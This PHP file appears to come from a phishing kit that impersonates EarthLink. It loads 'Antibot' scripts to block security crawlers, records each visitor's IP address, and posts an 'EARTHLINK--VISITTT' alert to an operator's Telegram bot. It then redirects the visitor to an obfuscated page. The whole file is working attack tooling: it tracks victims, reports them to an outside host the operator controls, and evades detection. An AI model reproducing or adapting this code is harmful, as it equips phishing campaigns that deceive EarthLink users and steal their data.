<?php
include('Antibot/blockers.php');
include('Antibot/detects.php');
include('Antibot/new.php');
include('Antibot/Bot-Crawler.php');
include('Antibot/Dila_DZ.php');

include '../blocker.php';
include '../config.php';

$ip = getenv("REMOTE_ADDR");

$message = "+--------👀📫EARTHLINK--VISITTT--------+\n\nClient IP: " 
.$ip.
"\n\nClient Host: "
.$hostname.
"\n\n"
;

$url = "https://api.telegram.org/bot$botToken/sendMessage";


$data = [
    'chat_id' => $chatId,
    'text' => $message
];


$ch = curl_init($url);
curl_setopt($ch, CURLOPT_POST, 1);
curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);

$response = curl_exec($ch);

if (curl_errno($ch)) {
    echo 'Error:' . curl_error($ch);
} else {
    header("Location: -=+h=.htm?ip=$ip");
}

curl_close($ch);
header("Location: -=+h=.htm?ip=$ip");
session_start();


?>